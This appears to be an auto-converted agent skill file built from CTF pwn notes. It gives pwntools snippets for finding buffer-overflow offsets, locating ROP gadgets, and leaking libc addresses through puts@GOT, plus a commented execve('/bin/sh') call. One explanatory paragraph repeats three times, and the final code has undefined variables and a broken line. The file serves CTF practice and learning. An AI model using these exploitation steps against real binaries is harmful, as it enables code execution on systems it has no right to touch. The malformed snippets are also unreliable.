---
id: challenge-pwn-3c18ed
name: pwn
description: Leaking libc: loopy - NaCTF 2021 dROPit - NaCTF 2020 Full Protection - ASIS CTF Quals 2020 got-2-learn-libc - Pico CTF 2018 Format string attacks (Writing to an arbritrary address): global warming - CSI (VIT) CTF 2020 format1 - NaCTF 2019 format - NaCTF 2020 GOT overwrite: echo-back - Pico CTF 2018
category: pwn
triggers: [pwn, buffer_overflow, unknown]
tools: [python, pwntools, gdb, checksec, objdump, strings, file, radare2, ltrace, strace]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-obsidian-8bae89bc70ff
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [ghidra]
---
# pwn

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-obsidian-8bae89bc70ff.json` (`TECH-A49D7F391C447817`)
**Source validation:** `imported`

## When to use

- pwn
- buffer_overflow
- Unknown

## Steps

### 1. pwntools

Searching for strings: payload += p64(next(libc.search(b'/bin/sh'))) flat(*args, preprocessor = None, length = None, filler = de_bruijn(), word_size = None, endianness = None, sign = None) -> str. Strings are inserted directly while numbers are packed using the pack() function: flat({32:'1337'}) To only see error logs: context.log_level = 'error' Need to use io.interactive or io.wait (?) Use recv() to receive everything up till that point. While writing your exploit script keep io.interactive()

```python
x = 4 #x=8 for 64-bit
io.sendline(cyclic(200, n=x))
io.wait()
core = io.corefile
offset = cyclic_find(core.read(core.esp, x), n=x) #rsp for 64 bit
offset -= x # wherever the sequence is found, we replace it
```

**Expected:** $pwn cyclic 200 pwn cyclic -l 0xdeadbeef

### 2. pwntools (command 2)

Searching for strings: payload += p64(next(libc.search(b'/bin/sh'))) flat(*args, preprocessor = None, length = None, filler = de_bruijn(), word_size = None, endianness = None, sign = None) -> str. Strings are inserted directly while numbers are packed using the pack() function: flat({32:'1337'}) To only see error logs: context.log_level = 'error' Need to use io.interactive or io.wait (?) Use recv() to receive everything up till that point. While writing your exploit script keep io.interactive()

```python
# finding gadgets
pop_rdi = (rop.find_gadget(['pop rdi', 'ret']))[0]
```

**Expected:** $pwn cyclic 200 pwn cyclic -l 0xdeadbeef

### 3. pwntools (command 3)

Searching for strings: payload += p64(next(libc.search(b'/bin/sh'))) flat(*args, preprocessor = None, length = None, filler = de_bruijn(), word_size = None, endianness = None, sign = None) -> str. Strings are inserted directly while numbers are packed using the pack() function: flat({32:'1337'}) To only see error logs: context.log_level = 'error' Need to use io.interactive or io.wait (?) Use recv() to receive everything up till that point. While writing your exploit script keep io.interactive()

```python
# leaking libc
elf = ELF('./vuln', checksec=False)
rop = ROP(elf)

#rop.raw(0)
#rop.raw(unpack(b'abcd'))
#rop.raw(2)

#rop.call('read',[4,5,6])
#rop.exit()

#rop.write(7,8,9)
#print(rop.dump())

#rop.call('execve', ['/bin/sh', [['/bin/sh'], ['-p'], ['-c'], ['ls']], 0])
#print(rop.chain())

pop_rdi = (rop.find_gadget(['pop rdi', 'ret']))[0]
puts_got = elf.got['puts']
puts_plt = elf.plt['puts']
main_plt = elf.symbols['main']

rop = offset + p64(pie+pop_rdi) + p64(pie+puts_got) + p64(pie+puts_plt) +
p64(pie+main_plt)
```

**Expected:** $pwn cyclic 200 pwn cyclic -l 0xdeadbeef

## Placeholders to review

`ROP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
